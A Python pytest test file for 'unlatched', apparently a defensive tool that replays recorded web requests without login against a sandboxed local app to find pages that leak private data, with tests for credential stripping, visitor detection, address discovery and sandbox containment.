"""Sending requests again. A small web server on this machine plays the sandbox."""

import base64
import gzip
import html
import re
import secrets
import socket
import sys
import threading
import time
import tracemalloc
from dataclasses import replace
from email.utils import formatdate
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from types import SimpleNamespace
from urllib.parse import quote

import httpx
import pytest

from unlatched.addon import ANSWER_HEADER, REPLAY_HEADER, request_value
from unlatched.classify import Answer, Verdict
from unlatched.record import BEFORE_LOGIN, LOGGED_IN, Exchange, NotOurNotes, Phase
from unlatched.replay import (
    ONLY_A_PART,
    PROXY_STOPPED,
    Replayer,
    Session,
    TimeLimit,
    by_a_visitor,
    check_after_logout,
    check_listings,
    check_logged_out,
    check_login_headers,
    check_other_account,
    check_well_known,
    find_own_address,
    find_way_out,
    is_logout,
    look_again,
    private_passwords,
    token_expiry,
    with_login,
    without_credentials,
    without_login,
)
from unlatched.sandbox import SandboxError
from unlatched.well_known import KINDS

CANARY = "unlatched-0a1b2c3d"
SECRET = "only-we-know"
BEFORE = Phase(BEFORE_LOGIN, None, 0.0)
ALICE = Phase(LOGGED_IN, "account 1", 10.0)
COOKIE = ("Cookie", "session=s1; theme=dark")


def get(path, *headers, status=200, started=11.0, **fields):
    return Exchange(
        started=started,
        method="GET",
        path=path,
        status=status,
        request_headers=list(headers),
        **fields,
    )


class QuietServer(ThreadingHTTPServer):
    def handle_error(self, request, client_address):
        # Some tests hang up early on purpose. A traceback of that looks as if something is wrong.
        if not isinstance(sys.exception(), ConnectionError):
            super().handle_error(request, client_address)


class App:
    """Answers with `pages[path]`: a text, or a function that gets the request."""

    def __init__(self):
        self.pages, self.seen, self.default = {}, [], (404, {}, "nothing here")
        self.secret = SECRET
        app = self

        class Handler(BaseHTTPRequestHandler):
            def do_GET(self):
                app.seen.append(
                    (self.requestline.split()[1], {k.lower(): v for k, v in self.headers.items()})
                )
                page = app.pages.get(self.path, app.default)
                page = page(self) if callable(page) else page
                status, headers, body = page if isinstance(page, tuple) else (200, {}, page)
                self.send_response_only(status)
                # Our proxy does this, but not if it had to make the answer itself.
                ours = self.headers.get(REPLAY_HEADER) == request_value(SECRET)
                if ours and not headers.get("Server", "").startswith("mitmproxy"):
                    self.send_header(ANSWER_HEADER, app.secret)
                for name, value in headers.items():
                    self.send_header(name, value)
                self.end_headers()
                self.wfile.write(body if isinstance(body, bytes) else body.encode())

            def log_message(self, *args):
                pass

        self.server = QuietServer(("127.0.0.1", 0), Handler)
        threading.Thread(target=self.server.serve_forever, args=(0.02,), daemon=True).start()
        self.url = f"http://127.0.0.1:{self.server.server_port}"

    def headers_for(self, path):
        return [headers for seen, headers in self.seen if seen == path]


@pytest.fixture
def web():
    app = App()
    yield app
    app.server.shutdown()
    app.server.server_close()


def test_the_test_server_only_reports_real_mistakes(web, capsys):
    def fail(error):
        def page(request):
            raise error

        return page

    web.pages = {"/gone": fail(BrokenPipeError()), "/mistake": fail(KeyError("a mistake"))}
    for path in web.pages:
        with pytest.raises(httpx.TransportError):
            httpx.get(web.url + path, trust_env=False)
    printed = capsys.readouterr().err
    assert "BrokenPipeError" not in printed
    assert "a mistake" in printed


def private(text):
    """A page that needs the session cookie."""

    def page(request):
        if "session=s1" in request.headers.get("Cookie", ""):
            return text
        return 401, {}, "log in first"

    return page


def check(web, logged_in, before=(), **options):
    recorded = {BEFORE: list(before), ALICE: list(logged_in)}
    replayer = Replayer(web.url, SECRET, pause=0)
    return check_logged_out(replayer, recorded, canary=CANARY, started=0.0, **options)


def verdicts(report):
    return {r.path: r.verdict for r in report.results}


def test_we_know_which_protected_pages_are_the_same_for_everyone(web):
    # Many apps give everyone the same frame on every address, and fill it with a script.
    count = iter(range(1000))
    web.default = lambda request: f"<title>app</title><script nonce=n{next(count)}></script>"
    web.pages = {
        "/closed": private("mine"),
        # Without a login, this one is the frame too, but with a login there is something in it.
        "/rendered": lambda r: "mine" if r.headers.get("Cookie") else web.default(r),
        "/moved": (302, {"Location": "/home"}, ""),
    }
    pages = ("/home", "/notes/7", *web.pages)
    found = {r.path: r for r in check(web, [get(path, COOKIE) for path in pages]).results}
    assert {r.verdict for r in found.values()} == {Verdict.PROTECTED}
    assert {p for p, r in found.items() if r.for_everyone} == {"/home", "/notes/7"}


@pytest.mark.parametrize(
    ("kind", "came_back", "expected"),
    [
        ("image/png", True, Verdict.SHIPPED),
        ("image/png", False, Verdict.REVIEW),  # refused, or without our text
        # The app can draw our name itself, and any page can have it. Those are no uploads.
        ("image/svg+xml", True, Verdict.REVIEW),
        ("text/html", True, Verdict.REVIEW),
        ("text/plain", True, Verdict.REVIEW),
    ],
)
def test_samples_only_came_with_the_app_if_a_picture_of_ours_came_back(
    web, kind, came_back, expected
):
    opened = time.time() - 100
    sample = {"Content-Type": "image/jpeg", "Last-Modified": formatdate(opened - 10, usegmt=True)}
    web.pages = {"/sample.jpg": (200, sample, "beach"), "/files/1": private("mine")}
    headers = [("Content-Type", kind)]
    ours = get("/files/1", COOKIE, canary_received=came_back, response_headers=headers)
    # The sample comes first, so this can't depend on the order.
    found = verdicts(check(web, [get("/sample.jpg", COOKIE), ours], opened=opened))
    assert found["/sample.jpg"] == expected
    assert verdicts(check(web, [get("/sample.jpg", COOKIE), ours]))["/sample.jpg"] == Verdict.REVIEW


def test_the_report_knows_which_pages_are_pictures_or_do_not_have_our_text(web):
    png = {"Content-Type": "Image/PNG"}
    web.pages = {
        "/open": "a dashboard",
        "/logo": (200, png, b"\x89PNG"),
        "/leak": CANARY,
        "/picture": (200, png, b"\x89PNG" + CANARY.encode()),
        "/packed": (200, {"Content-Encoding": "gzip, gzip"}, b"\x01"),
        "/long": "a" * 10_000_001,
        "/closed": private("mine"),
    }
    found = {r.path: r for r in check(web, [get(path, COOKIE) for path in web.pages]).results}
    assert {p for p, r in found.items() if r.picture} == {"/logo", "/picture"}
    reviews = {p for p, r in found.items() if r.verdict == Verdict.REVIEW}
    assert reviews == {"/open", "/logo", "/packed", "/long"}
    # We can't look inside the packed one, and we only read the start of the long one.
    assert {p for p in reviews if found[p].without_text} == {"/open", "/logo"}
    assert not found["/leak"].without_text and not found["/picture"].without_text


# --- A visitor in another browser, after a setup ----------------------------

LOGGED_IN_THERE = ("Authorization", 'App Client="Web", Version="10.11.5", Token="5e55ion5e55ion"')
VISITOR = ("Authorization", 'App Client="Web", Version="10.11.5"')
# What every browser sends by itself, also with other values.
USUAL = [("Content-Type", "application/json"), ("Cache-Control", "no-cache")]
FIREFOX = ("User-Agent", "Firefox")
CHROME = ("User-Agent", "Chrome")


def visits(web, *seen):
    """Tell which of these count as a visitor. The first browser is Chrome."""
    web.pages |= {"/login": "log in", "/api/methods": "[]", "/api/me": private("me")}
    kept = "Cookie", "connect.sid=k3pt-s3ssion"
    before = [get("/setup", CHROME, VISITOR, kept, started=1.0)]
    cookies = {"response_headers": [("Set-Cookie", "the_session=n3w-s3ssion; Path=/")]}
    logged_in = [
        get("/api/me", CHROME, LOGGED_IN_THERE, ("Cookie", "session=0ld-s3ssion; theme=dark")),
        get("/api/me", CHROME, kept),
        get("/", CHROME, ("X-Key", "k3y-of-the-app"), *USUAL, **cookies),
    ]
    replayer = Replayer(web.url, SECRET, pause=0)
    found = by_a_visitor(replayer, list(seen), before, logged_in)
    return found if found is None else [e.path for e in found]


def test_a_visitor_in_another_browser_is_believed(web):
    seen = [
        get("/login", FIREFOX),
        get("/api/methods", FIREFOX, VISITOR, ("Cookie", "theme=dark; the_session=of-a-visitor")),
        get("/api/me", FIREFOX, ("Accept", "application/json"), USUAL[1], status=401),
    ]
    assert visits(web, *seen) == ["/login", "/api/methods", "/api/me"]
    assert visits(web) == []


def test_the_first_browser_never_counts_as_a_visitor(web):
    # All private windows of a browser share their cookies. And its open page can ask for more.
    news = get("/api/me", CHROME, LOGGED_IN_THERE)
    assert visits(web, get("/login", CHROME)) == []
    assert visits(web, news, get("/login", FIREFOX), news) == ["/login"]
    assert visits(web, get("/login")) == []  # we don't know which browser this is


@pytest.mark.parametrize(
    "header",
    [
        LOGGED_IN_THERE,
        ("Cookie", "session=0ld-s3ssion"),
        ("Cookie", "a=b; session=n3w-s3ssion"),  # only in an answer until now
        ("X-Key", "k3y-of-the-app"),
        ("X-Other", "5e55ion5e55ion"),
        ("Cookie", "connect.sid=k3pt-s3ssion"),  # some apps keep the one from before the login
    ],
)
def test_nothing_counts_if_one_request_has_something_of_the_session(web, header):
    login = get("/login", FIREFOX)
    assert visits(web, login, get("/api/methods", FIREFOX, header)) is None
    secret = header[1].strip('"')[-14:]
    assert visits(web, login, get(f"/api/methods?a={secret}", FIREFOX)) is None


def test_an_address_with_a_credential_in_it_is_not_from_a_visitor(web):
    web.pages["/api/methods?api_key=short"] = "[]"
    seen = get("/login", FIREFOX), get("/api/methods?api_key=short", FIREFOX)
    assert visits(web, *seen) is None


def test_a_browser_that_was_used_before_is_no_visitor(web):
    # A session can change all the time, so we may not know this one.
    assert visits(web, get("/login", FIREFOX, ("Cookie", "session=another-one"))) is None


def test_someone_who_logs_in_after_all_is_no_visitor(web):
    # With a new session that we never saw. But what opens for them doesn't open for us.
    me = get("/api/me", FIREFOX, ("Cookie", "session=another-one"))
    assert visits(web, get("/login", FIREFOX), me) is None
    # What it opened until then was still as a visitor.
    log_in = Exchange(started=12.0, method="POST", path="/login", request_headers=[FIREFOX])
    assert visits(web, get("/login", FIREFOX), log_in, me) == ["/login"]
    assert visits(web, log_in) is None
    live = get("/live", FIREFOX, status=101)  # some apps do the whole login over this
    assert visits(web, get("/login", FIREFOX), live, me) == ["/login"]
    web.pages["/api/busy"] = 503, {}, ""
    assert visits(web, get("/login", FIREFOX), get("/api/busy", FIREFOX)) is None
    # Never ask for a logout link, and not again for what was open before the setup.
    web.seen.clear()
    assert visits(web, get("/setup", FIREFOX), get("/logout", FIREFOX)) is None
    assert web.seen == []


# --- The address of the app itself ------------------------------------------


def own(web, settings=""):
    return find_own_address(Replayer(web.url, SECRET, pause=0), settings, [3000])


def test_most_apps_work_on_every_address(web):
    web.pages["/"] = '<a href="/login">Log in</a>'
    assert own(web) is None
    assert own(web, "https://auth.example.com") is None


def test_an_app_that_loads_everything_from_its_own_address(web):
    web.pages["/"] = 302, {"Location": "/login"}, ""
    web.pages["/login"] = '<script src="http://localhost:3000/app.js"></script>'
    assert own(web) == "localhost:3000"
    # Without the replay header, these requests would end up in the recording.
    assert all(headers["x-unlatched-replay"] == request_value(SECRET) for _, headers in web.seen)


def test_an_app_that_only_has_its_address_in_the_settings(web):
    # Such an app can refuse forms from another address, without a word about it on the page.
    web.pages["/"] = "<form>"
    assert own(web, "http://localhost:3000") == "localhost:3000"


def test_pages_that_need_another_part_need_their_own_address_too(web):
    # The other part often only accepts pages from there, and cookies only work on the same host.
    replayer = Replayer(web.url, SECRET, pause=0)
    web.pages["/"] = '<script src="/app.js"></script>'

    def own(settings="", asked=()):
        return find_own_address(replayer, settings, [3000], [8000], asked)

    assert own() is None
    assert own("API_URL=http://localhost:8000") == "localhost:3000"
    assert own(asked=["127.0.0.1:8000"]) == "127.0.0.1:3000"
    assert own(asked=["localhost:3000"]) == "localhost:3000"
    # Its real address was replaced by ours, so the other part probably expects that one.
    assert own(web.url, asked=["localhost:8000"]) is None
    web.pages["/"] = "http://localhost:8000"
    assert own() == "localhost:3000"


def test_every_way_out_is_found_for_someones_own_browser(web):
    replayer = Replayer(web.url, SECRET, pause=0)
    web.pages["/"] = "hello"
    assert find_way_out(replayer, "", [3000, 8000]) is None
    assert find_way_out(replayer, "http://localhost:8000", [3000, 8000]) == "localhost:8000"


def over_https(text):
    return 200, {"X-Unlatched-Https": "1"}, text


def test_an_app_that_speaks_https_can_need_an_https_address(web):
    replayer = Replayer(web.url, SECRET, pause=0)
    settings = "https://localhost:8443"
    web.pages["/"] = "<form>"
    # Without HTTPS in the app itself, that address is for something in front of it.
    assert find_own_address(replayer, settings, [8443]) is None
    web.pages["/"] = over_https("<form>")
    assert find_own_address(replayer, settings, [8443]) == "localhost:8443"
    assert find_own_address(replayer, "https://localhost", [443]) == "localhost"
    assert find_own_address(replayer, "https://localhost:9000", [8443]) is None
    web.pages["/"] = over_https('<script src="https://localhost:8443/app.js"></script>')
    assert find_own_address(replayer, "", [8443]) == "localhost:8443"


def test_pages_that_need_a_part_with_https_need_their_own_address_too(web):
    replayer = Replayer(web.url, SECRET, pause=0)
    web.pages["/"] = "hello"
    settings = "API_URL=https://localhost:8443"
    assert find_own_address(replayer, settings, [3000], [8443]) == "localhost:3000"
    # This is how a browser writes port 443.
    assert find_own_address(replayer, "", [3000], [443], ["localhost"]) == "localhost:3000"
    web.pages["/"] = over_https("hello")
    assert find_own_address(replayer, "", [443], [8443], ["localhost:8443"]) == "localhost"


def test_an_https_address_is_a_way_out_for_someones_own_browser(web):
    # That can be the real app, also if the one in the sandbox only speaks plain HTTP.
    replayer = Replayer(web.url, SECRET, pause=0)
    web.pages["/"] = "hello"
    assert find_way_out(replayer, "https://localhost:8443", [8443]) == "localhost:8443"
    assert find_way_out(replayer, "https://localhost:9443", [8443]) is None


def test_an_app_that_got_our_address_keeps_it(web):
    # The real address in its settings was replaced, and this one is for something inside.
    web.pages["/"] = f'<script src="{web.url}/app.js"></script>'
    assert own(web, "http://localhost:3000/health") is None


def test_an_app_that_repeats_the_address_of_the_visitor_is_fine_with_its_own(web):
    web.pages["/"] = lambda request: f'<base href="http://{request.headers["Host"]}/">'
    assert own(web) is None
    assert own(web, "http://localhost:3000") == "localhost:3000"


def test_an_address_that_the_app_refuses_is_not_its_own(web):
    def page(request):
        ours = request.headers["Host"].startswith("127.0.0.1")
        return "hello" if ours else (400, {}, "Bad host")

    web.pages["/"] = page
    assert own(web, "http://localhost:3000") is None


def test_an_app_that_does_not_answer_on_an_address_does_not_need_it():
    # Some servers close the connection if they don't know the name.
    replayer = SimpleNamespace(url=httpx.URL("http://127.0.0.1:4000"))
    page = Answer("/", 200, [], b"hello")
    replayer.get = lambda path, headers: page if headers[0][1] == "127.0.0.1:4000" else None
    assert find_own_address(replayer, "http://localhost:3000", [3000]) is None


def test_the_real_app_on_the_same_address_is_never_asked(web):
    # On this machine, its own address can be the live app. So never follow a redirect to it.
    live = App()
    port = live.server.server_port
    try:
        web.pages["/"] = 302, {"Location": f"http://127.0.0.1:{port}/"}, ""
        found = find_own_address(Replayer(web.url, SECRET, pause=0), "", [port])
        assert found == f"127.0.0.1:{port}"
        assert live.seen == []
    finally:
        live.server.shutdown()
        live.server.server_close()


OPEN = "/__unlatched__/open"  # our proxy lets everyone in if we ask for this


@pytest.mark.parametrize("path", [OPEN, OPEN + "?a=1", "http://localhost:8000" + OPEN])
def test_we_never_ask_our_own_proxy_for_something(web, path):
    web.default = "hello"
    assert Replayer(web.url, SECRET, pause=0).get(path, []) is None
    assert web.seen == []


@pytest.mark.parametrize(
    "path", ["/" + OPEN, "/%5F%5Funlatched__/open", OPEN.upper(), "/a/.." + OPEN, "/a" + OPEN]
)
def test_an_address_that_only_looks_like_ours_goes_to_the_app(web, path):
    # Our proxy only looks at how the address starts, exactly as we send it.
    web.default = "hello"
    assert Replayer(web.url, SECRET, pause=0).get(path, []).ok
    assert [seen for seen, _ in web.seen] == [path]


def test_an_app_can_not_send_us_to_our_own_proxy(web):
    web.default = CANARY
    web.pages = {path: (302, {"Location": OPEN}, "") for path in ("/", "/a")}
    assert own(web) is None
    # Without its session, the second one is an address of ours, and so is the folder of the third.
    paths = ["/a", "/__unlatched__;sid=x/open", "/__unlatched__;sid=x/a.png"]
    pages = [get(path, COOKIE) for path in paths]
    assert Verdict.CONFIRMED not in verdicts(check(web, pages)).values()
    recorded = {BEFORE: [], ALICE: pages}
    check_listings(Replayer(web.url, SECRET, pause=0), recorded, canary=CANARY)
    assert not [path for path, _ in web.seen if path.startswith("/__unlatched__/")]


def test_an_app_that_redirects_forever_is_not_a_problem(web):
    web.pages["/"] = 302, {"Location": "/"}, ""
    assert own(web) is None


# --- Credentials ------------------------------------------------------------


def test_only_harmless_headers_are_sent_without_a_login():
    exchange = get(
        "/",
        COOKIE,
        ("Authorization", "Bearer x"),
        ("X-Strange-Login", "secret"),
        ("Accept", "application/json"),
        ("User-Agent", "browser"),
        ("Referer", "http://x/?token=1"),
    )
    assert without_login(exchange, before=[]) == [
        ("Accept", "application/json"),
        ("User-Agent", "browser"),
    ]


def test_a_header_from_before_login_is_harmless_if_the_value_is_the_same():
    before = [get("/", ("X-Api-Version", "2"), ("X-Token", "guest"), ("Cookie", "a=b"))]
    exchange = get("/", ("X-Api-Version", "2"), ("X-Token", "alice"), ("Cookie", "a=b"))
    assert without_login(exchange, before) == [("X-Api-Version", "2")]


# --- A key that is no secret ------------------------------------------------

KEY = "public-key-that-every-visitor-can-read"
ALICE_TOKEN = ("Authorization", "Bearer alice")


def keyed_api(web, *, locked=None):
    """Refuses whoever has no key, as Supabase does. Someone without the login gets `locked`."""

    def rows(request):
        if request.headers.get("apikey") != KEY:
            return 401, {}, "no API key"
        if locked and request.headers.get("Authorization") != ALICE_TOKEN[1]:
            return locked
        return f"<li>{CANARY}</li>"

    web.pages["/rows"] = rows


def sent_without_login(web, path):
    return [h for h in web.headers_for(path) if "authorization" not in h]


@pytest.mark.parametrize("where", ["/", "/assets/app.js"])
def test_a_key_that_every_visitor_can_read_goes_along_without_a_login(web, where):
    keyed_api(web)
    web.pages["/"] = "<script src=/assets/app.js></script>"
    web.pages["/assets/app.js"] = "start()"
    web.pages[where] = f'<script>const key = "{KEY}"</script>'
    before = [get("/", started=1), get("/assets/app.js", started=1)]
    report = check(web, [get("/rows", ("apikey", KEY), ALICE_TOKEN)], before)
    [result] = report.results
    assert result.verdict == Verdict.CONFIRMED
    assert result.needs == (("apikey", KEY),)
    assert "apikey" in result.reason


def test_a_key_that_a_visitor_can_not_read_stays_out(web):
    keyed_api(web)
    web.pages["/"] = "welcome"
    report = check(web, [get("/rows", ("apikey", KEY), ALICE_TOKEN)], [get("/", started=1)])
    assert verdicts(report) == {"/rows": Verdict.PROTECTED}
    assert not any("apikey" in h for h in sent_without_login(web, "/rows"))


# An empty list, or an error if the page asked for exactly one row.
@pytest.mark.parametrize("answer", ["[]", (406, {}, '{"message": "no rows"}')])
def test_rows_that_need_the_login_too_are_protected(web, answer):
    keyed_api(web, locked=answer)
    web.pages["/"] = KEY
    report = check(web, [get("/rows", ("apikey", KEY), ALICE_TOKEN)], [get("/", started=1)])
    assert verdicts(report) == {"/rows": Verdict.PROTECTED}


def test_an_empty_list_without_a_public_key_is_still_something_to_review(web):
    web.pages["/rows"] = lambda r: "[1]" if "session=s1" in r.headers.get("Cookie", "") else "[]"
    assert verdicts(check(web, [get("/rows", COOKIE)])) == {"/rows": Verdict.REVIEW}


def test_a_short_value_is_no_key(web):
    # Such as a number. It is on a page by chance, and says who we are.
    web.pages = {"/": "1 new message", "/rows": private("mine")}
    report = check(web, [get("/rows", COOKIE, ("X-User-Id", "1"))], [get("/", started=1)])
    assert verdicts(report) == {"/rows": Verdict.PROTECTED}
    assert not any("x-user-id" in h for h in web.headers_for("/rows") if "cookie" not in h)


def test_the_command_gets_a_key_that_a_visitor_already_sent(web):
    keyed_api(web)
    report = check(
        web,
        [get("/rows", ("apikey", KEY), ALICE_TOKEN)],
        [get("/settings", ("apikey", KEY), started=1)],
    )
    [result] = report.results
    assert result.needs == (("apikey", KEY),)


def test_the_command_only_gets_what_the_page_needs(web):
    keyed_api(web)
    # A browser sends such headers on every request, also before the login.
    browser, key = ("sec-ch-ua", '"Browser";v="1"'), ("apikey", KEY)
    report = check(
        web, [get("/rows", browser, key, ALICE_TOKEN)], [get("/", browser, key, started=1)]
    )
    [result] = report.results
    assert result.needs == (key,)
    assert "sec-ch-ua" not in result.reason


def test_the_command_leaves_out_a_header_that_the_page_does_not_need(web):
    web.pages["/rows"] = f"<li>{CANARY}</li>"
    version = ("X-Api-Version", "2")
    report = check(web, [get("/rows", version, ALICE_TOKEN)], [get("/", version, started=1)])
    [result] = report.results
    assert (result.verdict, result.needs) == (Verdict.CONFIRMED, ())


@pytest.mark.parametrize(
    ("path", "clean"),
    [
        ("/a?token=x&page=2", "/a?page=2"),
        ("/a?access_token=x", "/a"),
        ("/a?API_KEY=x&b=%2F&b=", "/a?b=%2F&b="),
        ("/a?mine=s1secret&b=1", "/a?b=1"),
        ("/a?monkey=1", "/a?monkey=1"),
        ("/a", "/a"),
    ],
)
def test_credentials_are_removed_from_the_address(path, clean):
    assert without_credentials(path, secrets={"s1secret"}) == clean


TOKEN = "tok-0123456789"


@pytest.mark.parametrize(
    ("path", "clean"),
    [
        (f"/a?authorization=Bearer%20{TOKEN}&b=1", "/a?b=1"),
        (f"/a?by=Bearer+{TOKEN}&b=1", "/a?b=1"),
        (f"/a?q=%7B%22t%22%3A%22{TOKEN}%22%7D&b=1", "/a?b=1"),
        (f"/a;jsessionid={TOKEN}?b=1", "/a?b=1"),
        ("/a;jsessionid=other;v=1/b", "/a;v=1/b"),
        (f"/a;x={TOKEN}/b", "/a/b"),
        (f"/x/{TOKEN}/b?c=1", "/x/your-login/b?c=1"),
        ("/x/tok%2D0123456789.png", "/x/your-login.png"),
        ("/a;v=1/b;c", "/a;v=1/b;c"),
        ("/a%2Fb/c%20d", "/a%2Fb/c%20d"),
        (f"/\udcff{TOKEN}/\udcff", "/%FFyour-login/\udcff"),
    ],
)
def test_a_token_is_removed_from_every_place_in_an_address(path, clean):
    assert without_credentials(path, secrets={TOKEN}, tokens={TOKEN}) == clean


def test_only_a_sure_token_is_removed_from_the_path(web):
    # Without the name in it, this address would be closed, and then the leak would stay hidden.
    web.pages["/users/jane-austen/notes"] = f"mine {CANARY}"
    names = ("user", "author", "theme", "auth_user", "session_user", "sess_name", "auth_email")
    for name in (*names, "authenticated_user"):
        page = get("/users/jane-austen/notes", ("Cookie", f"{name}=jane-austen"))
        assert verdicts(check(web, [page])) == {page.path: Verdict.CONFIRMED}


@pytest.mark.parametrize(
    ("value", "path"),
    [
        ("unlatched", f"/n/unlatched/{CANARY}"),  # the name of our account is in our text too
        ("unlatched", "/notes?owner=unlatched"),
        ("Robin-Tester", "/n/robin-tester/Robin-Tester"),
        ("robin%40example.com", "/n/robin@example.com/1"),
    ],
)
@pytest.mark.parametrize("header", ["Cookie", "Authorization"])
def test_our_own_name_in_a_login_does_not_hide_a_leak(web, header, value, path):
    login = f"auth={value}" if header == "Cookie" else f"Bearer {value}"
    web.pages[path] = f"mine {CANARY}"
    names = ["robin-tester", "robin@example.com"]
    report = check(web, [get(path, (header, login))], names=names)
    assert verdicts(report) == {path: Verdict.CONFIRMED}
    # The same for the folder of a file.
    web.pages["/up/unlatched/"] = listing(f"{CANARY}.txt")
    recorded = {BEFORE: [], ALICE: [get(f"/up/unlatched/{CANARY}.txt", (header, "auth=unlatched"))]}
    replayer = Replayer(web.url, SECRET, pause=0)
    folders = check_listings(replayer, recorded, canary=CANARY, names=names)
    assert [result.path for result in folders.results] == ["/up/unlatched/"]


@pytest.mark.parametrize(
    "header",
    [
        ("Authorization", f"Bearer {TOKEN}"),
        ("Cookie", f"connect.sid={TOKEN}"),
        ("Cookie", f"PHPSESSID={TOKEN}"),
        ("Cookie", f"my_session={TOKEN}"),
        ("Cookie", f"oauth2_proxy={TOKEN}"),
    ],
)
def test_a_page_with_the_session_in_its_path_is_not_a_leak(web, header):
    web.pages[f"/export/{TOKEN}/all.txt"] = f"mine {CANARY}"
    web.pages["/export/your-login/"] = listing("all.txt")
    pages = [get(f"/export/{TOKEN}/all.txt", header)]
    assert verdicts(check(web, pages)) == {"/export/your-login/all.txt": Verdict.PROTECTED}
    # The folders above it are in the report too.
    recorded = {BEFORE: [], ALICE: pages}
    folders = check_listings(Replayer(web.url, SECRET, pause=0), recorded, canary=CANARY)
    assert folders.closed == ["/export/"]
    assert [result.path for result in folders.results] == ["/export/your-login/"]


def test_the_setup_code_counts_as_a_credential(web):
    # A stranger doesn't know it, so an address that only works with the code is not a leak.
    web.pages["/a?by=c0de-1234&b=1"] = "mine"
    report = check(web, [get("/a?by=c0de-1234&b=1", COOKIE)], setup_code="c0de-1234")
    assert list(verdicts(report)) == ["/a?b=1"]
    with_code = web.headers_for("/a?by=c0de-1234&b=1")
    assert with_code
    assert all("cookie" in headers for headers in with_code)


def test_the_login_of_music_apps_is_removed_from_the_address():
    # Many music apps share an API that has the login in every address.
    path = "/rest/picture?u=me&t=0123456789abcdef&s=a1b2c3&id=7&f=json"
    assert without_credentials(path, secrets=set()) == "/rest/picture?id=7&f=json"
    plain = "/music/rest/hello?u=me&p=secret&v=1"
    assert without_credentials(plain, secrets=set()) == "/music/rest/hello?v=1"
    # Elsewhere, such short names can mean anything.
    assert without_credentials("/watch?t=12&s=3&u=me", secrets=set()) == "/watch?t=12&s=3&u=me"


def test_live_updates_do_not_slow_down_every_request(web):
    def stream(request):
        time.sleep(0.6)
        return 200, {}, "x"

    replayer = Replayer(web.url, SECRET, timeout=5, live_timeout=0.2)
    web.pages = {"/events?a=1": (200, {"Content-Type": "text/event-stream"}, "data: 1\n\n")}
    assert "data: 1" in replayer.get("/events?a=1", []).text
    web.pages = {"/events?a=2": stream, "/other": stream}
    assert replayer.get("/events?a=2", []) is None
    assert replayer.get("/other", []).status == 200


def test_an_error_from_the_proxy_is_not_an_answer_from_the_app(web):
    # The app can close a connection at the moment that the proxy wants to use it again.
    failures = [1, 1]

    def sometimes(request):
        if failures:
            failures.pop()
            return 502, {"Server": "mitmproxy 1.0"}, "server closed connection"
        return "page"

    replayer = Replayer(web.url, SECRET, timeout=5)
    web.pages = {
        "/a": sometimes,
        "/gone": (502, {"Server": "mitmproxy 1.0"}, "server closed connection"),
        "/own": (502, {}, "the app is broken"),
    }
    assert replayer.get("/a", []).text.strip() == "page"
    assert replayer.get("/gone", []) is None
    assert replayer.get("/own", []).status == 502


def test_the_control_uses_the_newest_session():
    first = get("/a", COOKIE, ("Authorization", "Bearer old"), started=11)
    second = get(
        "/b",
        ("Cookie", "session=s2"),
        ("Authorization", "Bearer new"),
        started=12,
        response_headers=[("Set-Cookie", "session=s3; Path=/"), ("Set-Cookie", "gone=; Max-Age=0")],
    )
    headers = with_login(first, [first, second])
    assert ("Cookie", "session=s3; theme=dark") in headers
    assert ("Authorization", "Bearer new") in headers


def test_the_control_asks_for_the_whole_page_again():
    exchange = get("/", ("If-None-Match", "x"), ("If-Modified-Since", "y"), ("Range", "bytes=0-1"))
    assert with_login(exchange, [exchange]) == []


# --- The replayer -----------------------------------------------------------


def test_requests_never_leave_the_sandbox(web):
    web.default = (302, {"Location": "http://192.0.2.1/"}, "")
    answer = Replayer(web.url, SECRET).get("//192.0.2.1/x", [])
    assert answer.status == 302
    assert [path for path, _ in web.seen] == ["//192.0.2.1/x"]
    for bad in ("http://192.0.2.1/", "@192.0.2.1/", "*", ""):
        with pytest.raises(ValueError):
            Replayer(web.url, SECRET).get(bad, [])
    with pytest.raises(ValueError):
        Replayer("http://192.0.2.1:80", SECRET)


def test_another_part_of_the_app_is_asked_through_the_same_port(web):
    web.pages["/x?y=1"] = "part"
    answer = Replayer(web.url, SECRET).get(
        "http://localhost:8000/x?y=1", [("host", "localhost:3000")]
    )
    assert (answer.path, answer.body) == ("http://localhost:8000/x?y=1", b"part")
    [headers] = web.headers_for("/x?y=1")
    assert headers["host"] == "localhost:8000"
    for bad in (
        "http://localhost.example.com/",
        "http://localhost:80@192.0.2.1/",
        "https://localhost/",
    ):
        with pytest.raises(ValueError):
            Replayer(web.url, SECRET).get(bad, [])


@pytest.mark.parametrize("path", ["/a%2Fb?x=%20&y=a+b&z", "/a/../b", "/caf%C3%A9?q=[1]"])
def test_the_address_is_sent_exactly_as_recorded(web, path):
    Replayer(web.url, SECRET).get(path, [])
    assert web.seen[0][0] == path


def test_cookies_from_one_answer_are_not_sent_with_the_next(web):
    web.default = (200, {"Set-Cookie": "session=s1; Path=/"}, "x")
    replayer = Replayer(web.url, SECRET)
    replayer.get("/a", [("Cookie", "session=s1")])
    replayer.get("/b", [])
    [headers] = web.headers_for("/b")
    assert "cookie" not in headers
    assert headers["x-unlatched-replay"] == request_value(SECRET)


def test_a_big_answer_is_cut_off(web):
    web.pages["/big"] = "x" * 3000
    assert len(Replayer(web.url, SECRET, max_size=1000).get("/big", []).body) <= 1000 + 65536


def test_an_answer_that_never_ends_is_cut_off(web):
    def forever(request):
        request.send_response(200)
        request.send_header(ANSWER_HEADER, SECRET)
        request.end_headers()
        request.wfile.write(f"data: {CANARY}\n\n".encode())
        request.wfile.flush()
        threading.Event().wait(3)
        return 200, {}, ""

    web.pages["/events"] = forever
    assert CANARY.encode() in Replayer(web.url, SECRET, timeout=0.5).get("/events", []).body


def test_no_answer_is_none(web):
    web.pages["/slow"] = lambda request: threading.Event().wait(2) or "late"
    assert Replayer(web.url, SECRET, timeout=0.3).get("/slow", []) is None


def test_too_many_requests_is_tried_once_more(web):
    answers = [(429, {"Retry-After": "0"}, ""), "fine"]
    web.pages["/"] = lambda request: answers.pop(0)
    assert Replayer(web.url, SECRET, pause=0).get("/", []).status == 200


# --- Check 1 ----------------------------------------------------------------


def test_each_page_gets_its_verdict(web):
    web.pages = {
        "/private": private("mine"),
        "/leak": f"<li>{CANARY}</li>",
        "/about": "about us",
        "/settings": "all settings",
    }
    pages = [get(path, COOKIE) for path in ("/private", "/leak", "/about", "/settings", "/gone")]
    report = check(web, [*pages, pages[0]], before=[get("/about", started=1)])
    assert verdicts(report) == {
        "/private": Verdict.PROTECTED,
        "/leak": Verdict.CONFIRMED,
        "/about": Verdict.PUBLIC,
        "/settings": Verdict.REVIEW,
        "/gone": Verdict.SKIPPED,
    }
    assert {r.account for r in report.results} == {"account 1"}
